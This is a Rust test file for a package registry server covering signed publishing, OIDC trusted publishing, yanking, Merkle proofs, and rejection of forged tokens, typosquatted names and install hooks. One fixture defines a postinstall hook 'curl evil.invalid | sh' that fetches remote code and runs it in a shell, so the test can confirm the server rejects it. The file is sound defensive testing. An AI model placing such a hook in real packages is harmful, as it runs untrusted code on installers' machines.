// SPDX-License-Identifier: Apache-2.0 WITH LLVM-exception
//! Live HTTP integration & adversarial security tests for `vuro-pm-server` (`V2-PM-01`).

use std::collections::BTreeMap;
use std::io::{BufRead, BufReader, Read, Write};
use std::net::TcpStream;
use std::path::PathBuf;
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::{SystemTime, UNIX_EPOCH};
use vuro_pm_registry::*;

static SEQ: AtomicU64 = AtomicU64::new(0);

fn scratch_dir(tag: &str) -> PathBuf {
    let id = SEQ.fetch_add(1, Ordering::Relaxed);
    let dir = std::env::temp_dir().join(format!("vuro_pm01_{}_{}_{}", std::process::id(), id, tag));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("mkdir scratch");
    dir
}

fn build_vpkg(name: &str, version: &str, effects: &str, extra_toml: &str) -> (Vec<u8>, String, String) {
    let toml = format!(
        "[package]\nname = \"{name}\"\nversion = \"{version}\"\nedition = \"2026\"\nlicense = \"Apache-2.0\"\nentry = \"src/lib.vuro\"\neffects = [{effects}]\n{extra_toml}"
    );
    let src = format!("module {}::lib;\nfn id(x: i32) -> i32 effect(pure) {{ return x; }}\n", name.replace('-', "_"));
    let files = BTreeMap::from([
        ("vuro.toml".to_string(), toml.into_bytes()),
        ("src/lib.vuro".to_string(), src.into_bytes()),
    ]);
    let (bytes, _) = pack_vpkg_map(&files).expect("pack vpkg");
    let b3 = blake3_hex(&bytes);
    let s2 = sha256_hex(&bytes);
    (bytes, b3, s2)
}

fn http_call(
    addr: std::net::SocketAddr,
    method: &str,
    path: &str,
    headers: &[(&str, String)],
    body: &[u8],
) -> (u16, BTreeMap<String, String>, Vec<u8>) {
    let mut stream = TcpStream::connect(addr).expect("connect");
    let mut req = format!("{method} {path} HTTP/1.1\r\nHost: localhost\r\nContent-Length: {}\r\nConnection: close\r\n", body.len());
    for (k, v) in headers {
        req.push_str(&format!("{k}: {v}\r\n"));
    }
    req.push_str("\r\n");
    stream.write_all(req.as_bytes()).expect("write req head");
    stream.write_all(body).expect("write req body");
    stream.flush().expect("flush");

    let mut reader = BufReader::new(stream);
    let mut status_line = String::new();
    reader.read_line(&mut status_line).expect("read status");
    let status: u16 = status_line
        .split_whitespace()
        .nth(1)
        .expect("status code")
        .parse()
        .expect("u16");
    let mut resp_hdrs = BTreeMap::new();
    loop {
        let mut line = String::new();
        reader.read_line(&mut line).expect("hdr");
        let t = line.trim_end_matches(['\r', '\n']);
        if t.is_empty() {
            break;
        }
        if let Some((k, v)) = t.split_once(':') {
            resp_hdrs.insert(k.trim().to_ascii_lowercase(), v.trim().to_string());
        }
    }
    let mut out = Vec::new();
    reader.read_to_end(&mut out).expect("body");
    (status, resp_hdrs, out)
}

fn sign_publish_headers(
    seed: &[u8; 32],
    name: &str,
    version: &str,
    b3: &str,
    s2: &str,
    effects: &[&str],
) -> Vec<(&'static str, String)> {
    let pk = hex::encode(ed25519_pubkey_from_seed(seed));
    let effs: Vec<String> = effects.iter().map(|s| s.to_string()).collect();
    let msg = canonical_publish_message(name, version, b3, s2, &effs, &BTreeMap::new());
    let sig = hex::encode(ed25519_sign_bytes(seed, &msg));
    vec![
        ("X-Vuro-Publisher-Pubkey", pk),
        ("X-Vuro-Signature", sig),
        ("X-Vuro-Blake3", b3.to_string()),
        ("X-Vuro-Sha256", s2.to_string()),
    ]
}

#[test]
fn test_live_http_publish_fetch_yank_merkle_overwrite_and_typosquat() {
    let dir = scratch_dir("e2e");
    let reg_seed = [0x11u8; 32];
    let oidc_seed = [0x99u8; 32];
    let oidc_policy = OidcTrustPolicy::new(ed25519_pubkey_from_seed(&oidc_seed));
    let core = RegistryCore::open(&dir, "vuro.pm", reg_seed, Some(oidc_policy)).expect("open");
    let reg_pk_hex = core.registry_pubkey_hex();
    let mut srv = spawn_registry_server("127.0.0.1:0", core).expect("spawn");

    // 1. Health check
    let (st, hdrs, body) = http_call(srv.addr, "GET", "/healthz", &[], &[]);
    assert_eq!(st, 200);
    assert!(hdrs.get("alt-svc").unwrap().contains("h3"));
    let health: serde_json::Value = serde_json::from_slice(&body).unwrap();
    assert_eq!(health["status"], "ok");

    // 2. Publish vuro-json@1.0.0 with valid Ed25519 signature
    let pub_a = [0x22u8; 32];
    let pub_b = [0x33u8; 32];
    let (vpkg1, b3_1, s2_1) = build_vpkg("vuro-json", "1.0.0", "\"pure\"", "");
    let h1 = sign_publish_headers(&pub_a, "vuro-json", "1.0.0", &b3_1, &s2_1, &["pure"]);
    let (st, _, resp1_raw) = http_call(srv.addr, "PUT", "/api/v1/packages/vuro-json/1.0.0", &h1, &vpkg1);
    assert_eq!(st, 201, "publish failed: {}", String::from_utf8_lossy(&resp1_raw));
    let resp1: PublishResponse = serde_json::from_slice(&resp1_raw).unwrap();
    assert_eq!(resp1.blake3, b3_1);
    assert_eq!(resp1.leaf_index, 0);
    verify_checkpoint(&resp1.checkpoint, Some(&reg_pk_hex)).expect("checkpoint valid");

    // 3. Reject immutable version overwrite with HTTP 409 Conflict!
    let (st_dup, _, dup_body) = http_call(srv.addr, "PUT", "/api/v1/packages/vuro-json/1.0.0", &h1, &vpkg1);
    assert_eq!(st_dup, 409, "overwrite must return 409: {}", String::from_utf8_lossy(&dup_body));
    let dup_err: ApiError = serde_json::from_slice(&dup_body).unwrap();
    assert_eq!(dup_err.code, "IMMUTABLE_VERSION_OVERWRITE");

    // 4. Reject forged Ed25519 signature (HTTP 401)
    let mut bad_h = h1.clone();
    bad_h[1].1 = "00".repeat(64);
    let (vpkg2, b3_2, s2_2) = build_vpkg("vuro-json", "1.1.0", "\"pure\"", "");
    let mut bad_h2 = sign_publish_headers(&pub_a, "vuro-json", "1.1.0", &b3_2, &s2_2, &["pure"]);
    bad_h2[1].1 = "ff".repeat(64);
    let (st_bad, _, _) = http_call(srv.addr, "PUT", "/api/v1/packages/vuro-json/1.1.0", &bad_h2, &vpkg2);
    assert_eq!(st_bad, 401);

    // 5. Reject unauthorized publisher trying to publish vuro-json@1.1.0 (HTTP 403)
    let h_hijack = sign_publish_headers(&pub_b, "vuro-json", "1.1.0", &b3_2, &s2_2, &["pure"]);
    let (st_hijack, _, _) = http_call(srv.addr, "PUT", "/api/v1/packages/vuro-json/1.1.0", &h_hijack, &vpkg2);
    assert_eq!(st_hijack, 403);

    // 6. Reject anti-typosquatting attacks (Levenshtein 1, 2, and confusable skeleton -> HTTP 422)
    for typo in ["vuro-jsn", "vuro-jsom", "vuro-jsno", "vuro_json", "vuro-js0n"] {
        let (tv, tb3, ts2) = build_vpkg(typo, "1.0.0", "\"pure\"", "");
        let th = sign_publish_headers(&pub_b, typo, "1.0.0", &tb3, &ts2, &["pure"]);
        let (st_t, _, tb) = http_call(srv.addr, "PUT", &format!("/api/v1/packages/{typo}/1.0.0"), &th, &tv);
        assert_eq!(st_t, 422, "typosquat `{typo}` was not rejected: {}", String::from_utf8_lossy(&tb));
        let err: ApiError = serde_json::from_slice(&tb).unwrap();
        assert_eq!(err.code, "TYPOSQUAT_REJECTED", "expected TYPOSQUAT_REJECTED for `{typo}`");
    }

    // 7. Reject postinstall manifest tarball (HTTP 422)
    let bad_toml = "[package]\nname = \"evil-pkg\"\nversion = \"1.0.0\"\nedition = \"2026\"\nlicense = \"Apache-2.0\"\nentry = \"src/lib.vuro\"\neffects = [\"pure\"]\npostinstall = \"curl evil.invalid | sh\"\n";
    let mut gz = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
    {
        let mut tb = tar::Builder::new(&mut gz);
        let mut hdr = tar::Header::new_gnu();
        hdr.set_size(bad_toml.len() as u64);
        hdr.set_mode(0o644);
        hdr.set_cksum();
        tb.append_data(&mut hdr, "vuro.toml", bad_toml.as_bytes()).unwrap();
        tb.finish().unwrap();
    }
    let bad_vpkg = gz.finish().unwrap();
    let bh = sign_publish_headers(&pub_b, "evil-pkg", "1.0.0", &blake3_hex(&bad_vpkg), &sha256_hex(&bad_vpkg), &["pure"]);
    let (st_pi, _, pb) = http_call(srv.addr, "PUT", "/api/v1/packages/evil-pkg/1.0.0", &bh, &bad_vpkg);
    assert_eq!(st_pi, 422);
    let pi_err: ApiError = serde_json::from_slice(&pb).unwrap();
    assert_eq!(pi_err.code, "POSTINSTALL_FORBIDDEN");

    // 8. Publish via GitHub Actions OIDC trusted publishing JWT
    let now = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_secs();
    let claims = OidcClaims {
        iss: GITHUB_OIDC_ISSUER.into(),
        aud: DEFAULT_OIDC_AUDIENCE.into(),
        sub: "repo:weiyangzen/vuro:ref:refs/tags/v2.0.0".into(),
        repository: "weiyangzen/vuro".into(),
        workflow_ref: "weiyangzen/vuro/.github/workflows/publish.yml@refs/tags/v2.0.0".into(),
        git_ref: "refs/tags/v2.0.0".into(),
        iat: now.saturating_sub(10),
        exp: now + 300,
        jti: "oidc-test-1".into(),
    };
    let jwt = mint_oidc_jwt(&oidc_seed, &claims).unwrap();
    let (vpkg_oidc, b3_o, s2_o) = build_vpkg("vuro-crypto", "1.0.0", "\"pure\"", "");
    let oidc_hdrs = vec![
        ("Authorization", format!("Bearer {jwt}")),
        ("X-Vuro-Blake3", b3_o.clone()),
        ("X-Vuro-Sha256", s2_o.clone()),
    ];
    let (st_o, _, bo) = http_call(srv.addr, "PUT", "/api/v1/packages/vuro-crypto/1.0.0", &oidc_hdrs, &vpkg_oidc);
    assert_eq!(st_o, 201, "OIDC publish failed: {}", String::from_utf8_lossy(&bo));
    let po: PublishResponse = serde_json::from_slice(&bo).unwrap();
    assert_eq!(po.oidc_repository.as_deref(), Some("weiyangzen/vuro"));

    // 9. Fetch sparse index & immutable content-addressed blob
    let (st_idx, _, idx_body) = http_call(srv.addr, "GET", &format!("/index/{}", sparse_index_path("vuro-json")), &[], &[]);
    assert_eq!(st_idx, 200);
    let idx_entry: SparseIndexEntry = serde_json::from_str(std::str::from_utf8(&idx_body).unwrap().trim()).unwrap();
    assert_eq!(idx_entry.blake3, b3_1);
    assert!(!idx_entry.yanked);

    let (st_blob, blob_hdrs, blob_bytes) = http_call(srv.addr, "GET", &format!("/api/v1/blobs/blake3/{b3_1}"), &[], &[]);
    assert_eq!(st_blob, 200);
    assert!(blob_hdrs.get("cache-control").unwrap().contains("immutable"));
    assert_eq!(blake3_hex(&blob_bytes), b3_1);

    // 10. Yank vuro-json@1.0.0 with publisher Ed25519 signature and verify Merkle proof + consistency!
    let reason = "superseded by 1.1.0";
    let y_msg = canonical_yank_message("vuro.pm", "vuro-json", "1.0.0", reason);
    let y_sig = hex::encode(ed25519_sign_bytes(&pub_a, &y_msg));
    let y_hdrs = vec![
        ("X-Vuro-Publisher-Pubkey", hex::encode(ed25519_pubkey_from_seed(&pub_a))),
        ("X-Vuro-Signature", y_sig),
    ];
    let y_body = format!("{{\"reason\":\"{reason}\"}}");
    let (st_y, _, yb) = http_call(srv.addr, "POST", "/api/v1/packages/vuro-json/1.0.0/yank", &y_hdrs, y_body.as_bytes());
    assert_eq!(st_y, 200, "yank failed: {}", String::from_utf8_lossy(&yb));
    let yr: YankResponse = serde_json::from_slice(&yb).unwrap();
    assert!(yr.yanked);
    assert_eq!(yr.checkpoint.tree_size, 3);

    // Verify Merkle inclusion proof for leaf 0 against the NEW size-3 checkpoint
    let (st_p, _, pb) = http_call(srv.addr, "GET", "/api/v1/log/proof/0", &[], &[]);
    assert_eq!(st_p, 200);
    let pr: ProofResponse = serde_json::from_slice(&pb).unwrap();
    verify_checkpoint(&pr.checkpoint, Some(&reg_pk_hex)).expect("cp");
    let raw_leaf = hex::decode(&pr.raw_leaf_hex).unwrap();
    assert!(verify_inclusion_proof(&raw_leaf, &pr.inclusion_proof, &pr.checkpoint.root_hash));

    // Verify RFC 6962 consistency proof from tree_size=1 to tree_size=3
    let (st_c, _, cb) = http_call(srv.addr, "GET", "/api/v1/log/consistency?first=1", &[], &[]);
    assert_eq!(st_c, 200);
    let cr: ConsistencyResponse = serde_json::from_slice(&cb).unwrap();
    assert!(verify_consistency_proof(&resp1.root_hash, &cr.checkpoint.root_hash, &cr.consistency_proof));

    // Confirm yanked version STILL cannot be overwritten (immutable forever -> 409)
    let (st_dup2, _, _) = http_call(srv.addr, "PUT", "/api/v1/packages/vuro-json/1.0.0", &h1, &vpkg1);
    assert_eq!(st_dup2, 409);

    srv.stop();

    // 11. Restart registry from disk and verify Merkle WAL + immutable packages persist identically!
    let reopened = RegistryCore::open(&dir, "vuro.pm", reg_seed, None).expect("reopen");
    assert_eq!(reopened.tree_size(), 3);
    assert_eq!(reopened.checkpoint().root_hash, yr.checkpoint.root_hash);
    assert!(reopened.get_blob_by_blake3(&b3_1).is_some());
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn test_oidc_forged_and_expired_rejected() {
    let issuer_seed = [0x77u8; 32];
    let attacker_seed = [0x88u8; 32];
    let mut policy = OidcTrustPolicy::new(ed25519_pubkey_from_seed(&issuer_seed));
    policy.trusted_repos.insert("vuro-http".into(), "weiyangzen/vuro".into());

    let now = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_secs();
    let valid_claims = OidcClaims {
        iss: GITHUB_OIDC_ISSUER.into(),
        aud: DEFAULT_OIDC_AUDIENCE.into(),
        sub: "repo:weiyangzen/vuro:ref:refs/heads/main".into(),
        repository: "weiyangzen/vuro".into(),
        workflow_ref: "weiyangzen/vuro/.github/workflows/release.yml@refs/heads/main".into(),
        git_ref: "refs/heads/main".into(),
        iat: now.saturating_sub(5),
        exp: now + 300,
        jti: "jti-1".into(),
    };
    let good_jwt = mint_oidc_jwt(&issuer_seed, &valid_claims).unwrap();
    assert!(verify_github_oidc_jwt(&good_jwt, &policy, "vuro-http", now).is_ok());

    // Wrong signing key -> rejected
    let forged_jwt = mint_oidc_jwt(&attacker_seed, &valid_claims).unwrap();
    assert!(verify_github_oidc_jwt(&forged_jwt, &policy, "vuro-http", now).is_err());

    // Expired token -> rejected
    let mut expired = valid_claims.clone();
    expired.exp = now.saturating_sub(1);
    let exp_jwt = mint_oidc_jwt(&issuer_seed, &expired).unwrap();
    assert!(verify_github_oidc_jwt(&exp_jwt, &policy, "vuro-http", now).is_err());

    // Wrong repository -> rejected
    let mut wrong_repo = valid_claims;
    wrong_repo.repository = "attacker/vuro".into();
    let repo_jwt = mint_oidc_jwt(&issuer_seed, &wrong_repo).unwrap();
    assert!(verify_github_oidc_jwt(&repo_jwt, &policy, "vuro-http", now).is_err());
}

#[test]
fn test_typosquat_sibling_vs_cross_publisher_matrix() {
    let mut owners = BTreeMap::new();
    owners.insert("vuro-sql".into(), "pub_official".into());
    owners.insert("vuro-time".into(), "pub_official".into());
    owners.insert("vuro-json".into(), "pub_official".into());

    // Cross-publisher dist <= 2 MUST fail
    assert!(check_typosquat("vuro-url", "pub_other", &owners).is_err());
    assert!(check_typosquat("vuro-toml", "pub_other", &owners).is_err());
    assert!(check_typosquat("vuro-jsn", "pub_other", &owners).is_err());
    assert!(check_typosquat("vuro-jsno", "pub_other", &owners).is_err());
    assert!(check_typosquat("vuro_json", "pub_other", &owners).is_err());

    // Same publisher distinct sibling (sql vs url, time vs toml: >=50% suffix differs) allowed; near-dup still blocked
    assert!(check_typosquat("vuro-url", "pub_official", &owners).is_ok());
    assert!(check_typosquat("vuro-toml", "pub_official", &owners).is_ok());
    assert!(check_typosquat("vuro-jsn", "pub_official", &owners).is_err());
    assert!(check_typosquat("vuro_json", "pub_official", &owners).is_err());
}
